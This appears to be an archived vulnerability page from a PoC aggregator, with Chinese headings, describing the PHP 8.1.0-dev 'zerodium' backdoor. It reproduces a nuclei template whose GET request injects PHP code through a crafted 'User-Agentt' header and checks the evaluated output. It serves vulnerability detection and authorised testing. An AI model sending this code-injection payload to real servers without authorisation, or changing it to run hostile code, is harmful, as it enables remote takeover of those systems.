---
title: 'php-zerodium-backdoor-rce: PHP 8.1.0-dev - Backdoor Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: php zerodium backdoor rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/php-zerodium-backdoor-rce.yaml
biupoc_url: https://poc.biu.life/ti/5gkheL1-_8jRteK_wOCffCeA2NuuIwzClko9ZvO0fpym4abNuhQuuk2ooKx3dDwaEXYxQIHZlrYyutYJMgJ1rgYIRs1m2iCLyb2_X_mo8plkW0SfGZbeYEVgli8
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/php-zerodium-backdoor-rce.yaml
- https://www.exploit-db.com/exploits/49933
- https://flast101.github.io/php-8.1.0-dev-backdoor-rce/
- https://amsghimire.medium.com/php-8-1-0-dev-backdoor-cb224e7f5914
- https://github.com/flast101/php-8.1.0-dev-backdoor-rce
- https://osintteam.blog/knife-the-invisible-wound-in-the-supply-chain-5a2df1d3683d
- https://rioasmara.com/2021/10/23/supply-chain-attack-php-8-1-0-dev-backdoor/
- https://github.com/fahmifj/php-8.1.0-dev-zerodium-rce
---

# php-zerodium-backdoor-rce: PHP 8.1.0-dev - Backdoor Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5gkheL1-_8jRteK_wOCffCeA2NuuIwzClko9ZvO0fpym4abNuhQuuk2ooKx3dDwaEXYxQIHZlrYyutYJMgJ1rgYIRs1m2iCLyb2_X_mo8plkW0SfGZbeYEVgli8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：php zerodium backdoor rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PHP 8.1.0-dev contains a backdoor dubbed 'zerodiumvar_dump' which can allow the execution of arbitrary PHP code.

## PoC

```yaml
id: php-zerodium-backdoor-rce

info:
  name: PHP 8.1.0-dev - Backdoor Remote Code Execution
  author: dhiyaneshDk
  severity: critical
  description: |
    PHP 8.1.0-dev contains a backdoor dubbed 'zerodiumvar_dump' which can allow the execution of arbitrary PHP code.
  reference:
    - https://news-web.php.net/php.internals/113838
    - https://flast101.github.io/php-8.1.0-dev-backdoor-rce/
    - https://github.com/flast101/php-8.1.0-dev-backdoor-rce/blob/main/revshell_php_8.1.0-dev.py
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-94
  metadata:
    max-request: 1
  tags: php,backdoor,rce,zerodium,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    headers:
      User-Agentt: zerodiumvar_dump(233333*333332);

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "int(77777355556)"
# digest: 490a00463044022070c3bc2ea2d6b35d335175e05bf4b89a7e5e30f2cf6b1f445316fb1f66011ab4022028ba0f677770d528f5e4fb681bbf16fca60e44a5f554a8865669225722ee400c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_php-zerodium-backdoor-rce-php-8-1-0-dev-backdoor-remote-code-execution.yaml`](../../pocs/2025/2025_php-zerodium-backdoor-rce-php-8-1-0-dev-backdoor-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/php-zerodium-backdoor-rce.yaml
- https://www.exploit-db.com/exploits/49933
- https://flast101.github.io/php-8.1.0-dev-backdoor-rce/
- https://amsghimire.medium.com/php-8-1-0-dev-backdoor-cb224e7f5914
- https://github.com/flast101/php-8.1.0-dev-backdoor-rce
- https://osintteam.blog/knife-the-invisible-wound-in-the-supply-chain-5a2df1d3683d
- https://rioasmara.com/2021/10/23/supply-chain-attack-php-8-1-0-dev-backdoor/
- https://github.com/fahmifj/php-8.1.0-dev-zerodium-rce
